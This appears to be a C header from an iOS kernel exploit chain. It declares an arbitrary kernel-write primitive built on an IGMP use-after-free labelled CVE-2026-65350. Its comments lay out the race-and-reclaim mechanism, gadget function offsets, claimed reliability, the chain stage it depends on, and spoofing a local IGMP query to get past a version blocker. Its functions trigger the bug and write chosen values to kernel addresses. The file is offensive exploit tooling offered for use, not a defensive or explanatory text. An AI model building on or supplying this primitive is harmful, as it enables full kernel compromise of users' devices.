#pragma once
#include <stdint.h>

// IGMP UAF kwrite candidate — CVE-2026-65350.
//
// The IGMP UAF is the ONLY surviving kwrite candidate (8/8 reliable on 27.0.1).
// The write gadget is at igmp_v1v2_queue_report(), offsets +0x58/+0x80/+0x88/+0x90.
//
// Mechanism: IGMP multicast group join → timer arm → socket close race →
// dangling igmp_ifinfo pointer → zone reclaim with attacker-controlled data →
// igmp_v1v2_queue_report() writes through corrupted fields.
//
// BLOCKER: The write gadget only fires for IGMP v1/v2 hosts. iOS 27 defaults
// to IGMP v3, and downgrading requires receiving a v1/v2 Query from a router
// (or spoofing one on the local network). This is the chain's main blocker.
//
// Chain position: Stage 3 (kwrite) — requires kread from KreadChainBackend.
// Source: iOS-Research kwrite-research (confirmed 8/8 reliable, write gadget alive).

typedef struct {
    int      uaf_triggered;     // 1 if UAF race won
    int      reclaim_hit;       // 1 if zone reclaim succeeded
    int      write_attempted;   // 1 if write gadget was exercised
    int      write_confirmed;   // 1 if kwrite verified via kread
    int      igmp_version;      // current IGMP version on interface (3=blocked)
    int      status;            // 0=success, negative=error
    char     detail[256];
} igmp_uaf_result_t;

// Probe current IGMP version on all interfaces.
// Returns the version (1, 2, or 3). v3 means the write gadget is blocked.
int igmp_uaf_probe_version(void);

// Attempt the IGMP UAF kwrite.
// kernel_base: from KASLR stage.
// target_addr: kernel address to write to.
// target_val: value to write.
// Returns 0 on success, negative on failure.
int igmp_uaf_write(uint64_t kernel_base, uint64_t target_addr, uint64_t target_val,
                   igmp_uaf_result_t *out);

// Full kwrite primitive (after successful init).
// Returns 0 on success.
int igmp_uaf_kwrite64(uint64_t addr, uint64_t val);
int igmp_uaf_kwrite32(uint64_t addr, uint32_t val);

// Is the IGMP kwrite ready?
int igmp_uaf_is_ready(void);

// Clean up.
void igmp_uaf_destroy(void);

// Log callback.
void igmp_uaf_set_logfn(void (*fn)(const char *s));
